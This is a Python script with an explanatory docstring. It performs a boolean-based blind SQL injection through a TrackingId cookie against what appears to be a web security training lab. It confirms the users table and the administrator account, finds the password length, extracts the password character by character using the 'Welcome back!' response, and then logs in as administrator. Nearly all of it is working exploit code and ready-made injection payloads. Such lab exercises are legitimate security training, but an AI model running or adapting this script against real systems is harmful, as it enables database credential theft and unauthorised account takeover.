"""
This script performs a blind SQL injection attack to determine the password of the administrator user. It first determines the length of the password by incrementing a counter until it receives a response indicating a successful condition. 
Then, it iterates through each character position of the password and tests all possible characters until it finds a match, building the password one character at a time. Finally, it uses the discovered password to log in as the administrator.

To determine table name using blind sql injection: "' AND (SELECT 'a' FROM users)='a' -- " return True only if users table exits
To determine username using blind sql injection: "' AND (SELECT 'a' FROM users WHERE username='administrator')='a' -- " return True only if administrator username exits
To determine password length using blind sql injection: "' AND (SELECT LENGTH(password) FROM users WHERE username='administrator')=1 -- " return True only if password length is 1
To determine password character using blind sql injection: "' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a' -- " return True only if first character of password is 'a'
"""
import requests

def determine_password_length():
    length = 1
    while True:
        payload = f"' AND (SELECT LENGTH(password) FROM users WHERE username='administrator')={length} -- "
        cookies = {'TrackingId': tracking_cookie + payload}
        response = session.get(url, cookies=cookies)
        if 'Welcome back!' in response.text:
            print(f"Password length: {length}")
            return length
        length += 1

session = requests.session()
url = 'https://0a2d004904556a4884b9128000700002.web-security-academy.net/login'
get_response = session.get(url)
tracking_cookie = get_response.cookies['TrackingId']
password_length = determine_password_length()
password = ''
for n in range(1, password_length + 1):
    letters = 'abcdefghijklmnopqrstuvwxyz0123456789'
    for c in letters:
        payload = f"' AND (SELECT SUBSTRING(password,{n},1) FROM users WHERE username='administrator')='{c}' -- "
        cookies = {'TrackingId': tracking_cookie + payload}
        response = session.get(url, cookies=cookies)
        if 'Welcome back!' in response.text:
            print(f"Character {n}: {c}")
            password += c
            break
print(f"Password: {password}")
payload = {
    'username': 'administrator',
    'password': password
}
response = session.post(url, data=payload)